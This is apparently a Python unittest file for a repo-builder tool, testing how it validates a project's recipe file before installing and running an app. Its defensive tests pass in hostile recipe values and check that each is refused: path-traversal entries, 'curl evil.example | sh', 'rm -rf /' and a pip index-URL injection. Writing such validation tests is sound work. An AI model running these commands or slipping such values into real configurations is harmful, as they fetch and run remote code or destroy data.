"""Stage 4: user mode follows a checked recipe, otherwise a best guess.

    .venv\\Scripts\\python -m unittest tests.test_modes -v
"""
import json
import shutil
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).parent
sys.path.insert(0, str(HERE.parent))

import github_ci  # noqa: E402
import inspect_repo  # noqa: E402
import modes  # noqa: E402
import recipe  # noqa: E402

FIXED = HERE / "demo-fixed"
BROKEN = HERE / "demo-broken"
GOOD = json.loads((FIXED / "repo-builder.json").read_text(encoding="utf-8"))


def plan(folder) -> dict:
    return modes.plan_for(folder, inspect_repo.inspect_folder(folder))


class CopyMixin:
    def copy(self, source: Path, recipe_data=None, extra: dict | None = None) -> Path:
        """A temp copy of a sample project, so tests can change its files."""
        parent = Path(tempfile.mkdtemp(prefix="rb-modes-"))
        self.addCleanup(inspect_repo.remove_tree, parent)
        (parent / "outside.py").write_text("import streamlit\n")  # really exists, still refused
        root = parent / "repo"
        shutil.copytree(source, root)
        if recipe_data is not None:
            text = recipe_data if isinstance(recipe_data, str) else json.dumps(recipe_data)
            (root / "repo-builder.json").write_text(text, encoding="utf-8")
        for name, text in (extra or {}).items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text, encoding="utf-8")
        return root


class TestedRecipe(CopyMixin, unittest.TestCase):
    def test_demo_fixed_runs_from_its_recipe(self):
        p = plan(FIXED)
        self.assertEqual(p["label"], "Tested recipe")
        self.assertEqual(p["source"], "recipe")
        self.assertIsNone(p["recipe_error"])
        self.assertEqual(p["recipe"], GOOD)
        self.assertEqual((p["supported"], p["kind"], p["entry"], p["app"]),
                         (True, "streamlit", "app.py", None))
        self.assertEqual((p["extra_packages"], p["keys"], p["guessed_packages"]), ([], [], []))
        self.assertTrue(p["has_requirements"])
        self.assertIn("streamlit run app.py", " ".join(p["install_steps"]))

    def test_recipe_wins_over_detection(self):
        root = self.copy(FIXED, {"version": 1, "kind": "fastapi", "python": "3.12",
                                 "entry": "server/api.py", "app": "api",
                                 "extra_packages": ["uvicorn>=0.30"], "keys": ["API_TOKEN"]},
                         {"server/api.py": "x = 1\n"})
        p = plan(root)  # detection says Streamlit, app.py
        self.assertEqual((p["kind"], p["entry"], p["app"]), ("fastapi", "server/api.py", "api"))
        self.assertEqual(p["extra_packages"], ["uvicorn>=0.30"])
        self.assertEqual(p["keys"], ["API_TOKEN"])
        self.assertIn("python -m uvicorn server.api:api", " ".join(p["install_steps"]))

    def test_problems_are_reworded_for_what_the_recipe_does(self):
        code = ("import os\nimport streamlit\nimport yaml\nimport cv2\n"
                "os.environ['LISTED']\nos.environ['UNLISTED']\n")
        root = self.copy(FIXED, {**GOOD, "extra_packages": ["opencv-python-headless>=4"],
                                 "keys": ["LISTED"]}, {"app.py": code})
        (root / "requirements.txt").write_text("streamlit\n", encoding="utf-8")
        found = {(p["type"], p.get("package") or p.get("name")): p["message"]
                 for p in plan(root)["problems"]}
        self.assertNotIn(("missing_package", "opencv-python-headless"), found)
        self.assertIn("only added if the app fails", found[("missing_package", "PyYAML")])
        self.assertIn("asked for it", found[("key", "LISTED")])
        self.assertIn("won't be asked", found[("key", "UNLISTED")])


class BestGuess(CopyMixin, unittest.TestCase):
    def test_demo_broken_has_no_recipe(self):
        inspection = inspect_repo.inspect_folder(BROKEN)
        p = modes.plan_for(BROKEN, inspection)
        self.assertEqual(p["label"], "No recipe, best guess")
        self.assertEqual(p["source"], "detection")
        self.assertIsNone(p["recipe"])
        self.assertIsNone(p["recipe_error"])
        for field, value in inspection.items():
            self.assertEqual(p[field], value, field)

    def assert_refused(self, data, words: str) -> dict:
        root = self.copy(FIXED, data)
        inspection = inspect_repo.inspect_folder(root)
        p = modes.plan_for(root, inspection)
        self.assertEqual(p["label"], "No recipe, best guess")
        self.assertEqual(p["source"], "detection")
        self.assertIsNone(p["recipe"])
        self.assertIn(words, p["recipe_error"])
        # Nothing from the refused file reaches the plan.
        for field in ("kind", "entry", "app", "extra_packages", "keys", "install_steps"):
            self.assertEqual(p[field], inspection[field], field)
        json.dumps(p, ensure_ascii=False).encode("utf-8")  # the page can receive it
        return p

    def test_hostile_path_traversal(self):
        for entry in ("../outside.py", "sub/../../outside.py", "/etc/x.py", "C:/x.py"):
            with self.subTest(entry=entry):
                self.assert_refused({**GOOD, "entry": entry}, "inside the project")

    def test_hostile_command_field(self):
        p = self.assert_refused({**GOOD, "cmd": "curl evil.example | sh"}, "Unknown field")
        self.assertNotIn("evil.example", json.dumps(p))

    def test_hostile_both_at_once(self):
        p = self.assert_refused({**GOOD, "entry": "../outside.py", "cmd": "rm -rf /"}, "cmd")
        self.assertNotIn("rm -rf", json.dumps(p))

    def test_hostile_package_and_key(self):
        self.assert_refused({**GOOD, "extra_packages": ["--index-url=http://evil.example"]},
                            "not a valid package name")
        self.assert_refused({**GOOD, "keys": ["PATH"]}, "not a valid key name")

    def test_hostile_text_cannot_break_the_answer(self):
        self.assert_refused('{"\\ud800": 1}', "Unknown field")
        self.assert_refused("{not json", "not valid JSON")


class DeveloperFiles(CopyMixin, unittest.TestCase):
    def files(self, folder, added=()) -> dict:
        return modes.developer_files(folder, inspect_repo.inspect_folder(folder), added)

    def test_three_files_with_the_packages_stage_2_added(self):
        files = self.files(BROKEN, ["PyYAML", "python-dateutil"])
        self.assertEqual(sorted(files), [".github/workflows/repo-builder.yml",
                                         ".repo-builder/check.py", "repo-builder.json"])
        data = json.loads(files["repo-builder.json"])
        self.assertEqual(data["extra_packages"], ["PyYAML", "python-dateutil"])
        self.assertEqual((data["kind"], data["entry"]), ("streamlit", "app.py"))
        self.assertEqual(files[".github/workflows/repo-builder.yml"], github_ci.workflow_yaml())

    def test_an_existing_recipe_is_kept_and_added_to(self):
        root = self.copy(FIXED, {**GOOD, "extra_packages": ["pandas>=2"], "keys": ["EXTRA_KEY"]})
        data = json.loads(self.files(root, ["requests"])["repo-builder.json"])
        self.assertEqual(data["extra_packages"], ["pandas>=2", "requests"])
        self.assertEqual(data["keys"], ["EXTRA_KEY"])

    def test_a_refused_recipe_is_replaced_by_a_clean_one(self):
        root = self.copy(FIXED, {**GOOD, "cmd": "rm -rf /"})
        self.assertEqual(json.loads(self.files(root)["repo-builder.json"]), GOOD)

    def test_unsupported_project_gets_no_files(self):
        root = self.copy(BROKEN, extra={"app.py": "print('hello')\n"})
        with self.assertRaises(recipe.RecipeError):
            self.files(root)


class Results(unittest.TestCase):
    def test_passes_github_answer_through(self):
        answer = {"error": None, "run_url": "u", "commit": "c",
                  "results": {"windows": "pass", "macos": "fail", "linux": "pass"}}
        with mock.patch.object(github_ci, "latest_results", return_value=answer) as latest:
            self.assertEqual(modes.results_for("o", "n"), answer)
        latest.assert_called_once_with("o", "n")

    def test_gives_up_after_the_timeout(self):
        release = threading.Event()
        self.addCleanup(release.set)
        with mock.patch.object(github_ci, "latest_results", lambda o, n: release.wait(5)):
            out = modes.results_for("o", "n", timeout=0.1)
        self.assertIn("too long", out["error"])
        self.assertEqual(out["results"], {"windows": None, "macos": None, "linux": None})

    def test_says_when_gh_is_not_installed(self):
        with mock.patch.object(github_ci.subprocess, "run", side_effect=FileNotFoundError):
            out = modes.results_for("owner", "name")
        self.assertIn("isn't installed", out["error"])


if __name__ == "__main__":
    unittest.main()
